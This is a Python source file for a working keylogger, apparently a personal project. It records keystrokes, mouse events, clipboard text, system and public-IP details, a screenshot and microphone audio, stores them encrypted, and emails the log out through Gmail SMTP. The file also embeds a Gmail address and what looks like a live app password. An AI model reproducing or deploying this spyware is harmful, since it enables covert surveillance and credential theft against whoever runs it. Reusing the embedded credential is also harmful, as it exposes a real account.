#Libraries

import os
import time
import threading
import logging
import socket
import platform
import smtplib
from email.mime.multipart import MIMEMultipart
from email.mime.text import MIMEText
from email.mime.base import MIMEBase
from email import encoders
from pynput import keyboard, mouse
from pynput.keyboard import Key, Listener
import win32clipboard
from PIL import ImageGrab
import numpy as np
from scipy.io.wavfile import write
import sounddevice as sd
from cryptography.fernet import Fernet
from requests import get

# === Setup Paths ===
file_directory = "D:\\Keylogger\\Python"
os.makedirs(file_directory, exist_ok=True)

log_file = os.path.join(file_directory, "log.txt")
system_info_path = os.path.join(file_directory, "systeminfo.txt")
clipboard_info_path = os.path.join(file_directory, "clipboard.txt")
audio_file_path = os.path.join(file_directory, "audio.wav")
screenshot_path = os.path.join(file_directory, "screenshot.png")
key_path = os.path.join(file_directory, "encryption.key")

# === Email Config ===
email_address = "completekeyloggerproject7@gmail.com"
password = "nqee muqg ndbf dong"
toaddr = "completekeyloggerproject7@gmail.com"

file_name = "log.txt"
file_path = "D:\\Keylogger\\Python\\log.txt"
extend = "\\"

# === Generate & Load Key ===
if not os.path.exists(key_path):
    with open(key_path, "wb") as key_file:
        key_file.write(Fernet.generate_key())
with open(key_path, "rb") as key_file:
    key = key_file.read()
fernet = Fernet(key)

# === Logging for Errors ===
logging.basicConfig(
    filename=os.path.join(file_directory, "debug.log"),
    level=logging.DEBUG,
    format="%(asctime)s - %(levelname)s - %(message)s"
)

def encrypt_and_save(data, path):
    try:
        # If file exists, decrypt the current content first
        if os.path.exists(path):
            with open(path, "rb") as f:
                try:
                    current_data = fernet.decrypt(f.read()).decode()
                except:
                    current_data = ""
        else:
            current_data = ""

        # Append new data to decrypted content
        full_data = current_data + data

        # Re-encrypt the full content
        encrypted = fernet.encrypt(full_data.encode())

        with open(path, "wb") as f:
            f.write(encrypted)

        print(f"🔐 {os.path.basename(path)} appended and encrypted.")
    except Exception as e:
        logging.error(f"Encryption error for {path}: {e}", exc_info=True)



def send_email(filename, attachment_path, to_address):
    try:
        msg = MIMEMultipart()
        msg['From'] = email_address
        msg['To'] = to_address
        msg['Subject'] = "Keylogger Log File"

        body = "Attached is the log file."
        msg.attach(MIMEText(body, 'plain'))

        # Open and attach the file
        with open(attachment_path, 'rb') as attachment:
            part = MIMEBase('application', 'octet-stream')
            part.set_payload(attachment.read())
            encoders.encode_base64(part)
            part.add_header('Content-Disposition', f"attachment; filename={filename}")
            msg.attach(part)

        # Establish SMTP connection
        server = smtplib.SMTP('smtp.gmail.com', 587)
        server.starttls()  # Secure the connection
        server.login(email_address, password)
        server.sendmail(email_address, to_address, msg.as_string())
        server.quit()

        print("Email sent successfully.")

    except Exception as e:
        print(f"Error sending email: {e}")

# Send the email
send_email(file_name,file_path, toaddr)

# === System Info ===
def computer_information():
    try:
        hostname = socket.gethostname()
        IPAddr = socket.gethostbyname(hostname)
        try:
            public_ip = get("https://api.ipify.org").text
        except:
            public_ip = "Could not get Public IP"

        data = (f"Hostname: {hostname}\n"
                f"Private IP: {IPAddr}\n"
                f"Public IP: {public_ip}\n"
                f"Processor: {platform.processor()}\n"
                f"System: {platform.system()} {platform.version()}\n"
                f"Machine: {platform.machine()}\n")

        encrypt_and_save(data, system_info_path)
    except Exception as e:
        logging.error("System info error", exc_info=True)

computer_information()

# === Clipboard ===
def copy_clipboard():
    try:
        win32clipboard.OpenClipboard()
        if win32clipboard.IsClipboardFormatAvailable(win32clipboard.CF_UNICODETEXT):
            pasted_data = win32clipboard.GetClipboardData()
        else:
            pasted_data = "No text found."
        win32clipboard.CloseClipboard()
        encrypt_and_save(f"Clipboard Data:\n{pasted_data}\n", clipboard_info_path)
    except Exception as e:
        logging.error("Clipboard error", exc_info=True)

copy_clipboard()

# === Audio ===

def record_audio():
    try:
        fs = 44100
        duration = 10  # seconds
        print("🎤 Recording audio...")

        audio_data = sd.rec(int(duration * fs), samplerate=fs, channels=2, dtype=np.int16)
        sd.wait()

        # Temporarily save the unencrypted audio
        temp_path = audio_file_path + ".temp"
        write(temp_path, fs, audio_data)

        # Read and encrypt the temp audio
        with open(temp_path, "rb") as f:
            encrypted_data = fernet.encrypt(f.read())

        # Overwrite the main audio file with encrypted data
        with open(audio_file_path, "wb") as f:
            f.write(encrypted_data)

        # Delete the temp plaintext file
        os.remove(temp_path)

        print("🔒 Audio recorded and encrypted successfully.")
    except Exception as e:
        logging.error("Audio recording failed", exc_info=True)
record_audio()


# === Screenshot ===
def capture_screenshot():
    try:
        screenshot = ImageGrab.grab()
        screenshot.save(screenshot_path)
        with open(screenshot_path, "rb") as f:
            encrypted_data = fernet.encrypt(f.read())
        with open(screenshot_path + ".enc", "wb") as f:
            f.write(encrypted_data)
    except Exception as e:
        logging.error("Screenshot error", exc_info=True)
capture_screenshot()

# === Reset Log Every 5 Min ===
def reset_log():
    try:
        encrypt_and_save("\n--- New Logging Session ---\n", log_file)
        print("[Session Reset] 🔐 Marked new session in log.")
    except Exception as e:
        logging.error("Failed to mark new session", exc_info=True)
    threading.Timer(300, reset_log).start()

# === Keyboard & Mouse Event Handlers ===
def on_press(key):
    try:
        log = f"Key '{key.char}' pressed\n"
    except AttributeError:
        log = f"Special Key '{key}' pressed\n"

    print(f"[DEBUG] Logging: {log.strip()}")
    encrypt_and_save(log, log_file)


def on_release(key):
    if key == Key.esc:
        return False

def on_move(x, y):
    encrypt_and_save(f"Mouse moved to ({x}, {y})\n", log_file)

def on_click(x, y, button, pressed):
    if pressed:
        encrypt_and_save(f"Mouse clicked at ({x}, {y}) with {button}\n", log_file)

def on_scroll(x, y, dx, dy):
    encrypt_and_save(f"Scrolled at ({x}, {y}) {'up' if dy > 0 else 'down'}\n", log_file)

# === Background Listeners ===
def start_listeners():
    key_listener = keyboard.Listener(on_press=on_press, on_release=on_release)
    mouse_listener = mouse.Listener(on_move=on_move, on_click=on_click, on_scroll=on_scroll)
    key_listener.start()
    mouse_listener.start()
    print("🟢 Keyboard and Mouse listeners started.")

# === MAIN RUN ===
if __name__ == "__main__":
    reset_log()
    start_listeners()
    while True:
        time.sleep(10)